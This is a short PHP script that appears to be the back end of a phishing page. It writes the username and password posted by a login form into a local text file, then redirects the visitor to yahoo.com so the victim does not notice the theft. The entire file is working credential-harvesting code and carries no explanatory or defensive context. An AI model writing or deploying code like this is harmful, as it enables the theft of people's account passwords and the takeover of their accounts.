<?php

file_put_contents("usernames.txt", "Account: " . $_POST['username'] . " Pass: " . $_POST['passwd'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://yahoo.com');
exit();
